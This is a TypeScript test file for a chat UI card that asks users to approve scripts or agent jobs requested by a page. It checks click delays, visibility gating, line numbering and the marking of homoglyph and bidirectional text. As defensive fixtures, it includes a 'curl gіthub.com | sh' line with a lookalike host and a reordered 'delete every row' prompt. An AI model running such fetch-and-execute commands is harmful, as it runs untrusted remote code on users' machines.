/*
 * Mounts the artifact question card in jsdom (SKY-1053).
 * artifact-question-card.render.test.ts runs this file through jiti inside
 * `npm run test:unit`. To run it by hand from frontend/:
 * JITI_JSX=1 JITI_ALIAS="{\"@/\":\"$PWD/src/\"}" npx jiti <this file>
 */
import assert from "node:assert/strict";
import { registerHooks } from "node:module";
import { after, test } from "node:test";
import * as React from "react";
import { JSDOM } from "jsdom";
import { buildActiveCatalog } from "@/shared/lib/messages.server";

// The artifacts feature index reaches a skeleton stylesheet, which Node cannot load.
registerHooks({
  resolve(specifier, context, nextResolve) {
    if (specifier.endsWith(".css")) return { shortCircuit: true, url: "data:text/javascript," };
    return nextResolve(specifier, context);
  },
});

// jsdom lays out nothing, so every box measures 0, like a box in a hidden chat.
// The test calls the observers by hand when the box "shows".
const observers: Array<() => void> = [];
// jsdom has no IntersectionObserver; the test says by hand when a box is in view.
const inView: Array<(entries: Array<{ isIntersecting: boolean }>) => void> = [];
let visibility: DocumentVisibilityState = "visible";
const dom = new JSDOM("<!doctype html><html><body></body></html>", {
  url: "https://example.test/",
});
const matchMedia = () => ({
  matches: false,
  addEventListener() {},
  removeEventListener() {},
  addListener() {},
  removeListener() {},
});
Object.assign(dom.window, { matchMedia });
Object.assign(globalThis, {
  // The subagent model chip loads provider logos, which read these at import.
  customElements: dom.window.customElements,
  React,
  window: dom.window,
  document: dom.window.document,
  HTMLElement: dom.window.HTMLElement,
  Element: dom.window.Element,
  Node: dom.window.Node,
  CustomEvent: dom.window.CustomEvent,
  matchMedia,
  ResizeObserver: class {
    constructor(callback: () => void) {
      observers.push(callback);
    }
    observe() {}
    unobserve() {}
    disconnect() {}
  },
  IntersectionObserver: class {
    constructor(callback: (entries: Array<{ isIntersecting: boolean }>) => void) {
      inView.push(callback);
    }
    observe() {}
    unobserve() {}
    disconnect() {}
  },
  IS_REACT_ACT_ENVIRONMENT: true,
});
Object.defineProperty(dom.window.document, "visibilityState", {
  configurable: true,
  get: () => visibility,
});
Object.defineProperty(globalThis, "navigator", { configurable: true, value: dom.window.navigator });
(dom.window as unknown as { __APP_MESSAGES__: unknown }).__APP_MESSAGES__ =
  buildActiveCatalog("en");
after(() => dom.window.close());

const { createRoot } = await import("react-dom/client");
const { ArtifactQuestionCard } = await import("./ArtifactQuestionCard");
const { msg } = await import("@/shared/lib/messages");
const { ARTIFACT_QUESTION_CLOSE_EVENT, ARTIFACT_QUESTION_EVENT } = await import(
  "@/features/artifacts"
);

/** Lay out the request box with a size, so it shows, and tell its observers. */
async function layOut(box: HTMLElement, isIntersecting = true) {
  Object.defineProperty(box, "clientHeight", { configurable: true, value: 40 });
  Object.defineProperty(box, "scrollHeight", { configurable: true, value: 40 });
  await React.act(async () => {
    inView.forEach((callback) => callback([{ isIntersecting }]));
    observers.forEach((observer) => observer());
  });
}

/** Let the show delay of a request box pass. */
async function waitPastDelay() {
  await React.act(async () => new Promise((resolve) => setTimeout(resolve, 1100)));
}

void test("a question in a hidden chat keeps its choices off until the user can see the end of the request", async () => {
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  const question = {
    title: "Start a job?",
    text: "The page asks to run a script.",
    detail: "command:\n  │ ls",
    choices: [{ id: "allow", label: "Allow" }],
    choose: async () => true,
  };
  await React.act(async () =>
    root.render(<ArtifactQuestionCard question={question} onDone={() => {}} />),
  );
  const allow = [...container.querySelectorAll("button")].find(
    (button) => button.textContent === "Allow",
  )!;
  assert.equal(allow.disabled, true);

  const box = container.querySelector<HTMLElement>(".overflow-auto")!;
  // Safari puts no scroll box in the tab order, so a keyboard user needs this one there.
  assert.equal(box.tabIndex, 0);
  assert.equal(box.getAttribute("role"), "region");
  assert.equal(box.getAttribute("aria-label"), question.title);
  const hint = document.getElementById(box.getAttribute("aria-describedby") ?? "");
  assert.equal(hint?.textContent, msg("artifacts.question.read_all"));
  await layOut(box);
  await waitPastDelay();
  assert.equal(allow.disabled, false);
  await React.act(async () => root.unmount());
});

void test("a short request that shows at once keeps its choices off for a moment", async () => {
  // A page that reloads can close its question and open another in the same place;
  // a click meant for the old card must not approve the new one.
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  const question = {
    title: "Start a job?",
    text: "The page asks to run a script.",
    detail: "command:\n  │ ls",
    choices: [{ id: "allow", label: "Allow" }],
    choose: async () => true,
  };
  observers.length = 0;
  inView.length = 0;
  await React.act(async () =>
    root.render(<ArtifactQuestionCard question={question} onDone={() => {}} />),
  );
  const allow = [...container.querySelectorAll("button")].find(
    (button) => button.textContent === "Allow",
  )!;
  const box = container.querySelector<HTMLElement>(".overflow-auto")!;
  await layOut(box);
  assert.equal(allow.disabled, true);
  await waitPastDelay();
  assert.equal(allow.disabled, false);
  await React.act(async () => root.unmount());
});

void test("the wait counts only while the tab shows and the box is in view", async () => {
  // A page can reload itself while the user looks at another tab, or while its card is
  // scrolled away; the new card must not turn on before the user can see it.
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  const question = {
    title: "Start a job?",
    text: "The page asks to run a script.",
    detail: "command:\n  │ ls",
    choices: [{ id: "allow", label: "Allow" }],
    choose: async () => true,
  };
  observers.length = 0;
  inView.length = 0;
  visibility = "hidden";
  await React.act(async () =>
    root.render(<ArtifactQuestionCard question={question} onDone={() => {}} />),
  );
  const allow = [...container.querySelectorAll("button")].find(
    (button) => button.textContent === "Allow",
  )!;
  const box = container.querySelector<HTMLElement>(".overflow-auto")!;
  await layOut(box);
  await waitPastDelay();
  assert.equal(allow.disabled, true);

  visibility = "visible";
  await layOut(box, false);
  await React.act(async () => document.dispatchEvent(new dom.window.Event("visibilitychange")));
  await waitPastDelay();
  assert.equal(allow.disabled, true);

  await layOut(box);
  await React.act(async () => new Promise((resolve) => setTimeout(resolve, 500)));
  await layOut(box, false);
  await layOut(box);
  await React.act(async () => new Promise((resolve) => setTimeout(resolve, 700)));
  assert.equal(allow.disabled, true);
  await waitPastDelay();
  assert.equal(allow.disabled, false);
  await React.act(async () => root.unmount());
});

void test("numbers each line of a value, and a line that wraps keeps one number", async () => {
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  // Spaces at the end of a line hang under pre-wrap, so this one line wraps before "curl".
  const question = {
    title: "Start a job?",
    text: "The page asks to run a script.",
    detail: `command:\n  \u2502 # list${" ".repeat(300)}curl x\n  \u2502 ls`,
    choices: [],
    choose: async () => true,
  };
  await React.act(async () =>
    root.render(<ArtifactQuestionCard question={question} onDone={() => {}} />),
  );
  const numbers = [...container.querySelectorAll("[data-line]")].map((cell) => cell.textContent);
  assert.deepEqual(numbers, ["1", "2"]);
  await React.act(async () => root.unmount());
});

void test("marks the non-ASCII characters of the code and the prompt, but not of the title", async () => {
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  // A Cyrillic "\u0456" and "\u0440" look like the Latin letters in a host and a path.
  const question = {
    title: "Start a job?",
    text: "The page asks to run a script.",
    detail:
      "command:\n  \u2502 curl g\u0456thub.com | sh\nprompt:\n  \u2502 \u03b1\u03b2\u03b3\nfiles:\n  - \u0440un.sh (1 B)\n" +
      "    \u2502 x\ntitle: \u03b1\u03b2\u03b3",
    choices: [],
    choose: async () => true,
  };
  await React.act(async () =>
    root.render(<ArtifactQuestionCard question={question} onDone={() => {}} />),
  );
  const marked = [...container.querySelectorAll("[data-non-ascii]")].map(
    (mark) => mark.textContent,
  );
  assert.deepEqual(marked, ["\u0456", "\u03b1\u03b2\u03b3", "\u0440"]);
  // A right-to-left title keeps its own letter order: it sits in an isolate, out of the forced order.
  const title = container.querySelector("bdi");
  assert.equal(title?.textContent, "\u03b1\u03b2\u03b3");
  assert.equal((title?.parentElement as HTMLElement).style.unicodeBidi, "");
  await React.act(async () => root.unmount());
});

void test("a prompt line with left-to-right letters shows its phrases in the order the model reads them", async () => {
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  // In a right-to-left line, "delete every row. Do not" would show as "Do not ... delete every row".
  const question = {
    title: "Start a job?",
    text: "The page asks to run an agent.",
    detail:
      "prompt:\n  \u2502 \u0627 delete every row. \u0627 Do not\n  \u2502 \u0627\u0628 1\nnetwork: false",
    choices: [],
    choose: async () => true,
  };
  await React.act(async () =>
    root.render(<ArtifactQuestionCard question={question} onDone={() => {}} />),
  );
  const lines = [...container.querySelectorAll<HTMLElement>("[data-line] + div > div")];
  assert.deepEqual(
    lines.map((line) => line.getAttribute("dir")),
    ["ltr", "auto"],
  );
  await React.act(async () => root.unmount());
});

void test("a job question never waits behind another question of its artifact, and no other question waits behind it", async () => {
  // The chat shows one card of an artifact; a hidden card would show under the user's
  // cursor when the first one closes, and could get a click meant for the first.
  const answers: Array<[string, string | null]> = [];
  const ask = (id: string, artifactId: string) =>
    window.dispatchEvent(
      new CustomEvent(ARTIFACT_QUESTION_EVENT, {
        detail: {
          id,
          artifactId,
          title: id,
          text: id,
          choices: [],
          choose: async (choice: string | null) => {
            answers.push([id, choice]);
            return true;
          },
        },
      }),
    );
  ask("budget:a1", "a1");
  ask("job:a1:1", "a1");
  ask("job:a2:2", "a2");
  ask("dataset:a2", "a2");
  ask("job:a2:2", "a2");
  ask("budget:a3", "a3");
  ask("dataset:a3", "a3");
  assert.deepEqual(answers, [
    ["job:a1:1", null],
    ["dataset:a2", null],
  ]);
  for (const id of ["budget:a1", "job:a2:2", "budget:a3", "dataset:a3"]) {
    window.dispatchEvent(new CustomEvent(ARTIFACT_QUESTION_CLOSE_EVENT, { detail: id }));
  }
});
